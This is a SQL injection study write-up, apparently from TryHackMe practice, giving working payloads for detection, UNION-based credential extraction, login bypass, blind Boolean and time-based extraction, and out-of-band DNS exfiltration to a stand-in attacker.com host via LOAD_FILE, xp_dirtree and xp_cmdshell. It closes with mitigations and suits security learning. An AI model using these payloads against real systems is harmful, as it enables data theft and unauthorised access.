# SQL Injection — Detection, In-Band, Blind & Out-of-Band Techniques

**Category:** Web Application Security — SQL Injection (OWASP Top 10 — Injection)
**Platform:** TryHackMe / General Methodology

## Overview

This write-up is a comprehensive, end-to-end reference for SQL injection: how to detect it in the first place, and then the full range of exploitation techniques across all three major SQLi classes — **In-Band** (error-based and UNION-based), **Blind** (authentication bypass, Boolean-based, and time-based), and **Out-of-Band** (DNS/HTTP exfiltration). Each technique is documented with working payloads and the reasoning behind each step.

## 1. Detecting SQL Injection

Before committing to a full exploitation path, a handful of lightweight probes confirm whether input reaches a SQL query unsanitized:

| Payload | What a Positive Result Looks Like |
|---|---|
| `'` (single quote) | A raw database error is returned — input is likely concatenated directly into the query |
| `"` (double quote) | Same idea, for queries that wrap input in double quotes instead |
| `;--` | Different application behavior (e.g. altered content) — confirms comment syntax is being processed |
| `OR 1=1` | Changed results — confirms the input sits directly inside the query's logic/conditions |

## Part 1 — In-Band SQL Injection

### A. Error-Based SQL Injection

Exploits database error messages that a misconfigured application displays directly to the user. Injecting a single quote (`'`) into a vulnerable parameter might surface:
```
You have an error in your SQL syntax; check the manual that corresponds
to your MySQL server version for the right syntax to use near ''1'' at line 1
```
This single error reveals: the database engine (**MySQL**), that the input is wrapped in single quotes, and that the application doesn't handle SQL errors gracefully — all of which informs more precise follow-up payloads for deliberately triggering further information-leaking errors.

### B. Union-Based SQL Injection

Uses the `UNION` operator to append an attacker-controlled `SELECT` query to the original one, pulling data from any table the database user can access.

**Step 1 — Determine the column count** (UNION requires both queries to have matching column counts):
```sql
1 UNION SELECT 1            -- error (wrong column count)
1 UNION SELECT 1,2          -- error (still wrong)
1 UNION SELECT 1,2,3        -- success! Table has 3 columns
```

**Step 2 — Identify which columns are actually rendered on the page.** Force the original query to return nothing (e.g. `0`) so only the UNION output appears:
```sql
0 UNION SELECT 1,2,3
```
Whichever number(s) appear in the page content mark the usable "extraction columns" for data display.

**Step 3 — Extract the database name:**
```sql
0 UNION SELECT 1,2,database()
```

**Step 4 — Enumerate tables** via `information_schema`:
```sql
0 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'database_name'
```

**Step 5 — Enumerate columns:**
```sql
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'target_table'
```

**Step 6 — Extract data:**
```sql
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM target_table
```

## Part 2 — Blind SQL Injection

### A. Authentication Bypass

**What makes it "blind":** the application shows neither query results nor error messages — success/failure is inferred purely from application **behavior** (logged in? page changed? response delayed?).

**How login queries typically work:**
```sql
SELECT * FROM users WHERE username='bob' AND password='secret123' LIMIT 1;
```
The application just checks whether **any row** is returned. The attacker's goal, therefore, isn't knowing a valid credential — it's making the query return a row regardless of what's actually stored.

**Classic bypass payloads** (entered as the username field, with anything in password):
```sql
' OR 1=1;--        -- works when username is wrapped in single quotes
' OR 1=1#          -- uses # as the MySQL comment character
" OR 1=1--         -- for queries using double quotes around input
```

### B. Boolean-Based Blind SQL Injection

The application returns a binary true/false signal — different page content, a JSON flag (`{"taken":true}` vs `{"taken":false}`), or a subtle HTML difference — which is used to ask the database arbitrary yes/no questions.

**Example scenario:** a username-availability checker (`?username=admin` → `{"taken":true}`) backed by:
```sql
SELECT * FROM users WHERE username = '%username%' LIMIT 1;
```

**Step 1 — Confirm injection** with an always-true condition:
```sql
admin123' UNION SELECT 1,2,3 WHERE database() LIKE '%';--
```
If the response shows `{"taken":true}`, injection is confirmed.

**Step 2 — Guess the database name character by character:**
```sql
admin123' UNION SELECT 1,2,3 WHERE database() LIKE 'a%';--   -- false
admin123' UNION SELECT 1,2,3 WHERE database() LIKE 'b%';--   -- false
...
admin123' UNION SELECT 1,2,3 WHERE database() LIKE 's%';--   -- true! first letter is 's'
```
Then move to the second character (`sa%`, `sb%`, `sc%`...) and continue until the full name is recovered.

**Step 3 — Recover table and column names** using the identical character-by-character technique against `information_schema`:
```sql
admin123' UNION SELECT 1,2,3 FROM information_schema.tables WHERE table_schema = 'db_name' AND table_name LIKE 'a%';--
```
Repeat against `information_schema.columns`, then against the actual data values. **Slow but completely reliable** — it works even when every other output channel is fully locked down.

### C. Time-Based Blind SQL Injection

Used when the application gives **zero** visual or behavioral signal — identical content, status code, and headers regardless of input. The only remaining signal is **response time**.

MySQL's `SLEEP()` function pauses execution for N seconds, only when wrapped in a condition that evaluates true:
```sql
admin123' UNION SELECT SLEEP(5),2 WHERE database() LIKE 's%';--
```
A ~5-second delay confirms the database name starts with `s`; an immediate response means false.

**Step 1 — Find the column count:**
```sql
admin123' UNION SELECT SLEEP(5);--        -- no delay (wrong column count)
admin123' UNION SELECT SLEEP(5),2;--      -- 5-second delay (2 columns!)
```

**Step 2 — Enumerate data** using the exact same character-by-character `LIKE` technique as Boolean-Based — but watching the clock (delay = true, no delay = false) instead of the page content.

## Part 3 — Out-of-Band (OOB) SQL Injection

Used when neither in-band response content nor timing gives a usable signal. OOB relies on **two separate channels**:
- The **attack channel** — the normal web request carrying the injection payload.
- The **data channel** — a separate, outbound network request (DNS or HTTP) the database server itself makes back to attacker-controlled infrastructure, carrying the exfiltrated data embedded in the request.

### MySQL — `LOAD_FILE()` Triggering a DNS Lookup
```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.attacker.com\\share'));
```
**Mechanics:**
1. `(SELECT database())` resolves to the actual database name (e.g. `webapp_db`).
2. `CONCAT()` builds the UNC path `\\webapp_db.attacker.com\share`.
3. `LOAD_FILE()` attempts to read that path — on Windows, this triggers a **DNS lookup** for `webapp_db.attacker.com`.
4. The attacker's own authoritative DNS server receives and logs that lookup — the data (`webapp_db`) is exfiltrated as the DNS subdomain itself.

### MSSQL — `xp_dirtree` Triggering a DNS Lookup
```sql
EXEC master..xp_dirtree '\\attacker.com\share';
```
Attempts to list a remote directory, triggering the same DNS-based exfiltration mechanism as above.

### MSSQL — `xp_cmdshell` (If Enabled) for Direct OS Command Execution
```sql
EXEC xp_cmdshell 'nslookup data.attacker.com';
```
If enabled, runs OS commands directly, so `nslookup`/`curl`/etc. can be used to ship arbitrary data out over DNS or HTTP. **Note:** `xp_cmdshell` is disabled by default on modern MSSQL installs, but `xp_dirtree` remains available and is still commonly leveraged in real engagements.

## Key Takeaways

- **The detection phase (`'`, `"`, `;--`, `OR 1=1`) should always come first** and costs almost nothing — it immediately signals which exploitation class (in-band vs. blind vs. OOB) is even worth pursuing.
- **Column-count discovery (via incrementing `UNION SELECT`) is the universal first gate** for both error-based/UNION-based and time-based techniques — nothing else works until this is nailed down.
- **Blind SQLi doesn't require seeing any data directly** — it requires only a reliable, repeatable true/false signal (content difference or timing), making it exploitable even against extremely well-locked-down applications that leak zero information in their responses.
- **Time-based blind injection is the technique of last resort** — it's reliable precisely because it needs no visible signal at all, but it is also the slowest, since every single character of every piece of data costs a full request-response round trip.
- **Out-of-band injection exists for the rare case where even timing isn't usable** — e.g. the request is asynchronous, heavily cached, or the response is otherwise decoupled from the query's actual execution — at the cost of requiring attacker-controlled external infrastructure (a DNS server under the attacker's control) to receive the exfiltrated data.
- **`information_schema` is the universal map of an unknown database** — the exact same enumeration logic (tables → columns → data) applies whether working with UNION-based, Boolean-based, or time-based extraction; only the *signal* used to read each answer changes.

## Mitigation

- Use **parameterized queries / prepared statements** exclusively — never concatenate user input directly into SQL strings, regardless of injection class this write-up covers.
- Apply the **principle of least privilege** to database accounts used by the application — a compromised web-app DB user should never have rights to read `information_schema` system tables for unrelated databases, execute `xp_cmdshell`, or access `LOAD_FILE`.
- Disable dangerous stored procedures (`xp_cmdshell`, `xp_dirtree`) unless explicitly and narrowly required.
- Suppress verbose database error messages in production; log them server-side instead of returning them to the client.
- Apply **egress filtering** on database servers to prevent outbound DNS/HTTP requests to arbitrary external hosts — directly closing off the out-of-band exfiltration channel.
- Deploy a WAF with SQLi signature detection as defense-in-depth, understanding it is not a substitute for parameterized queries.
- Rate-limit and monitor for query patterns consistent with blind SQLi probing (many near-identical requests differing by a single character/condition).

## Tools Used

- Manual payload crafting (across all three SQLi classes)
- `information_schema` — universal database/table/column enumeration
- Attacker-controlled authoritative DNS server — for out-of-band exfiltration capture

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
